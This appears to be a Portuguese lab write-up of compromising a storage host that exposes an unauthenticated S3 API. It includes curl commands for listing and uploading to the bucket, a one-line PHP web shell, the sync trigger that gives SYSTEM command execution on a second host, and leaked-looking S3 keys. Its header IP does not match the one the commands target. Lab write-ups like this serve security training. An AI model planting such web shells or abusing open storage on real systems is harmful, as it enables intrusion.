# Storage — 192.168.131.168 ✅ COMPROMETIDO

## Informações do Host

| Campo     | Valor                       |
|-----------|-----------------------------|
| IP        | 192.168.131.168             |
| OS        | Ubuntu Linux (OpenSSH 8.9p1)|
| Função    | Servidor de armazenamento S3-compatível |
| Flag      | N/A (host de suporte, sem proof.txt) |

## Portas Abertas

```
22/tcp  open  ssh   OpenSSH 8.9p1 Ubuntu
80/tcp  open  http  TwistedWeb/24.3.0
```

## Enumeração

### Varredura Nmap

```bash
nmap -sC -sV -p- --min-rate 5000 192.168.151.168
```

O servidor web na porta 80 retorna resposta vazia com header `TwistedWeb/24.3.0`, um servidor HTTP Python/Twisted. Ao tentar acessar caminhos diretamente, a API retorna respostas XML no formato S3:

```xml
<Error>
  <Code>NoSuchBucket</Code>
  <Message>The specified bucket does not exist</Message>
</Error>
```

### Descoberta do Bucket S3

O servidor implementa a API S3 da AWS. Listagem de buckets sem autenticação:

```bash
curl -s "http://192.168.151.168/?list-type=2"
```

**Resposta:**
```xml
<ListAllMyBucketsResult>
  <Owner>
    <DisplayName>webfile</DisplayName>
  </Owner>
  <Buckets>
    <Bucket>
      <Name>storage</Name>
      <CreationDate>2026-07-23T13:14:18.000Z</CreationDate>
    </Bucket>
  </Buckets>
</ListAllMyBucketsResult>
```

Bucket encontrado: **`storage`** — acessível sem autenticação.

### Listagem do Bucket

```bash
curl -s "http://192.168.151.168/storage?list-type=2"
```

Arquivos no bucket:
- `department-ids.csv`
- `products.csv`
- `users-info.csv`

## Exploração — Upload de Web Shell

O bucket S3 não requer autenticação para operações de escrita (`PUT`). O conteúdo do bucket é sincronizado periodicamente com o diretório web de MS01 (`http://192.168.151.170/storage/`), o que permite **Remote Code Execution**.

### Upload do Web Shell

```bash
# Criar web shell PHP
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload para o bucket sem autenticação
curl -s -X PUT "http://192.168.151.168/storage/shell.php" \
  --data-binary @shell.php \
  -H "Content-Type: application/php"
```

**Verificação:**
```bash
curl -s "http://192.168.151.168/storage?list-type=2" | grep -o '<Key>[^<]*</Key>'
# <Key>shell.php</Key>  ← confirmado no bucket
```

Após disparar o sync em MS01 (`POST /sync.php`), o arquivo `shell.php` fica acessível em:
```
http://192.168.151.170/storage/shell.php?cmd=whoami
→ nt authority\system
```

## Papel no Ataque

Este host é o ponto de entrada da cadeia. A misconfiguration crítica é:

1. **API S3 exposta sem autenticação** — qualquer cliente pode fazer upload de arquivos.
2. **Sincronização automática** com diretório web-executável em MS01.
3. **Combinação lethal**: upload de `.php` → sync → execução como SYSTEM.

## Credenciais Descobertas

As credenciais S3 usadas pelo aplicativo CloudSync foram encontradas no código-fonte de MS01:

```
AWS_KEY:    AWS_KEY_47dbe0d90dcd71eb6b371e75e5fe9bc5
AWS_SECRET: AWS_SECRET_26ebe67e93fbd2f9e906a85275cab135
```

*(Essas credenciais não eram necessárias pois o servidor não validava autenticação.)*
